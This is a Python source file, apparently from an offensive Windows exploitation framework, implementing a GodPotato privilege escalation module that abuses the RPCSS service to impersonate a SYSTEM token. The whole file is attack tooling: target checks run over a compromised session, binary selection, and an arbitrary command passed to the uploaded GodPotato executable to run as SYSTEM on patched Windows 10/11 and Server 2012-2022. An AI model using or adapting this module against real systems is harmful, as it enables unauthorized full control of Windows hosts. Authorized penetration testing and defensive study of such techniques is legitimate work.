"""
winxploit.modules.escalation.potato.god_potato - GodPotato
============================================================

Implements the GodPotato privilege escalation technique which abuses
the Windows RPC Service (RPCSS) to achieve SYSTEM token impersonation.

**Mechanism**: GodPotato exploits the RPCSS service's internal
authentication mechanism.  By manipulating RPC OXID resolution locally,
it obtains a SYSTEM-level impersonation token without requiring DCOM
activation or external network connections.  This makes it work reliably
on modern, fully-patched Windows systems where older Potato variants are
blocked.

This is currently the **most broadly effective** Potato variant,
working on Windows 10/11 and Server 2012-2022 including systems with
all current patches applied.

Affected OS: Windows 10/11, Windows Server 2012-2022.

MITRE ATT&CK: T1134.001 (Access Token Manipulation: Token Impersonation)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from typing import Any

from winxploit.core.module_base import (
    OpsecRating,
    OptionType,
    Reliability,
)
from winxploit.core.module_result import CheckResult
from winxploit.modules.escalation.potato.base import PotatoModuleBase


class GodPotato(PotatoModuleBase):
    """GodPotato privilege escalation via RPC Service (RPCSS) abuse.

    The most broadly effective modern Potato variant.  Works on fully
    patched Windows 10/11 and Server 2012-2022 by exploiting internal
    RPC authentication without requiring DCOM activation, external
    network connections, or specific CLSIDs.

    Requires SeImpersonatePrivilege (typically present in service accounts
    such as IIS APPPOOL, NETWORK SERVICE, LOCAL SERVICE).
    """

    # -- Module metadata ---------------------------------------------------

    name = "escalation/potato/god_potato"
    description = (
        "GodPotato -- RPC Service (RPCSS) based impersonation for SYSTEM "
        "escalation on modern patched Windows"
    )
    authors = ["@BeichenDream", "Hackchive Labs"]
    references = [
        "https://github.com/BeichenDream/GodPotato",
        "https://attack.mitre.org/techniques/T1134/001/",
    ]
    mitre_attack = ["T1134.001"]
    required_privileges = ["SeImpersonatePrivilege"]
    opsec_rating = OpsecRating.LOW
    opsec_artifacts = [
        "Binary upload to target filesystem",
        "Process creation (GodPotato executable)",
        "RPC internal authentication manipulation",
    ]
    reliability = Reliability.STABLE
    affected_os = [
        "Windows 10 (all builds)",
        "Windows 11",
        "Windows Server 2012",
        "Windows Server 2012 R2",
        "Windows Server 2016",
        "Windows Server 2019",
        "Windows Server 2022",
    ]

    variant_name = "god_potato"
    variant_binary = "GodPotato-NET4.exe"

    # -- Options -----------------------------------------------------------

    def _register_options(self) -> None:
        super()._register_options()
        self.register_option(
            name="DOTNET_VERSION",
            description="Target .NET version for the binary: NET2 or NET4",
            option_type=OptionType.ENUM,
            required=False,
            default="NET4",
            choices=["NET2", "NET4"],
        )

    # -- Check -------------------------------------------------------------

    async def check(self, session: Any) -> CheckResult:
        """Verify SeImpersonatePrivilege and RPCSS service availability."""
        base_check = await super().check(session)
        if not base_check.vulnerable:
            return base_check

        # Verify RPCSS is running
        try:
            stdout, _, rc = await self._exec(
                session, 'sc query RPCSS | findstr STATE'
            )
            if stdout and "RUNNING" in stdout.upper():
                return CheckResult.likely_vulnerable(
                    confidence=0.90,
                    details=(
                        "SeImpersonatePrivilege present and RPCSS service "
                        "is running.  GodPotato should be effective."
                    ),
                )
            return CheckResult.likely_vulnerable(
                confidence=0.60,
                details=(
                    "SeImpersonatePrivilege present but RPCSS state "
                    "could not be confirmed."
                ),
            )
        except Exception:
            return base_check

    # -- Command args ------------------------------------------------------

    def _build_command_args(self) -> str:
        """Build GodPotato command-line arguments."""
        command = self.get_option("COMMAND")
        dotnet = self.get_option("DOTNET_VERSION")

        # Update binary name based on .NET version selection
        if dotnet == "NET2":
            self.variant_binary = "GodPotato-NET2.exe"
        else:
            self.variant_binary = "GodPotato-NET4.exe"

        args = [
            f'-cmd "{command}"',
        ]

        return " ".join(args)
